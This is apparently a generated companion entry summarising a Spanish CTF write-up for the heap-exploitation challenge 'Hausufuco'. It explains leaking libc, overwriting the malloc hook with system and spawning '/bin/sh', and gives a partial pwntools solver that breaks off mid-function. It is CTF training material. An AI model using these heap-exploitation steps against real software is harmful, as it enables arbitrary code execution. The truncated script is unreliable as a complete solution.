# Hausufuco

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2230BC54722F4A7C`
> Repository: CaliphalHounds/nnctf2025_writeups
> Original path: pwn/Hausufuco/solver/writeup.md
> Source: https://github.com/CaliphalHounds/nnctf2025_writeups/blob/6f2fa1b03ad0ec1435a360f9c5004e0ca3cab692/pwn/Hausufuco/solver/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `heap_exploitation`
**Platform:** Unknown
**Difficulty:** 

## Description

En los tiempos antiguos, cuando los vientos del norte llevaban secretos entre las montañas, existía el Palacio del Hausufuco. Esta majestuosa fortaleza fue construida por la Casa de Kazehara como un bastión de conocimiento y poder, donde los guardianes custodiaban el legendario secreto del Hausufuco. Solo aquellos que pudieran superar las pruebas del palacio y descifrar los secretos ocultos en sus cámaras de memoria podrían alcanzar la verdad. ¿Serás digno de conocerla?

## Concept

En los tiempos antiguos, cuando los vientos del norte llevaban secretos entre las montañas, existía el Palacio del Hausufuco. Esta majestuosa fortaleza fue construida por la Casa de Kazehara como un bastión de conocimiento y poder, donde los guardianes custodiaban el legendario secreto del Hausufuco. Solo aquellos que pudieran superar las pruebas del palacio y descifrar los secretos ocultos en sus cámaras de memoria podrían alcanzar la verdad. ¿Serás digno de conocerla?

## Objective

Reproduce the documented solution for Hausufuco and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Archivos
- Paso 5 — Disparo: ejecutar `system("/bin/sh")

## Tools

python, pwntools, gdb, ghidra

## Phases

### analysis: Archivos

Hausufuco

**Expected:** Binario ELF

### analysis: Paso 5 — Disparo: ejecutar `system("/bin/sh")`

Queda provocar una llamada a malloc que pase como primer argumento un puntero a la cadena "/bin/sh". En System V AMD64, el primer argumento de una función va en RDI; cuando el hook se invoca, el primer parámetro es el tamaño solicitado. Si logramos que el programa interprete como "tamaño” el puntero a "/bin/sh", entonces el hook (ya redirigido a system) se invocará como: system("/bin/sh"); Cómo lo conseguimos aquí: A partir de libc_base, localizamos la cadena "/bin/sh" (está embebida en libc). V

**Expected:** from pwn import *

elf = context.binary = ELF("Hausufuco")
libc = ELF(b"./libc/glibc_2.28_no-tcache/libc.so.6")

gs = '''
continue
'''

def start():
    if args.GDB:
        return gdb.debug(
            [elf.path],        
            gdbscript=gs
        )
    else:
        return process(elf.path)

def leak():
    io.sendlineafter(b"destino:", b"6")

    # Primer leak: system()
    system_leak = int(io.recvline().strip(), 16)
    log.success(f"system @ {hex(system_leak)}")

    # Calculamos base de libc
    libc.address = system_leak - libc.sym.system
    log.success(f"libc base @ {hex(libc.address)}")

    # Segundo leak: heap base
    heap = int(io.recvline().strip(), 16)
    log.success(f"heap base @ {hex(heap)}")

    return system_leak, heap

def build(size, name=b"A"):
    io.sendlineafter(b"destino:", b"1")
    io.sendlineafter(b"Tamano", str(size).encode())

    if isinstance(name, str):
        name = name.encode()

    io.sendafter(b"Nombre", name + b"\n")

def build2(siz

## Source

- Repository: `CaliphalHounds/nnctf2025_writeups`
- Path: `pwn/Hausufuco/solver/writeup.md`
- Commit: `6f2fa1b03ad0ec1435a360f9c5004e0ca3cab692`
- URL: https://github.com/CaliphalHounds/nnctf2025_writeups/blob/6f2fa1b03ad0ec1435a360f9c5004e0ca3cab692/pwn/Hausufuco/solver/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
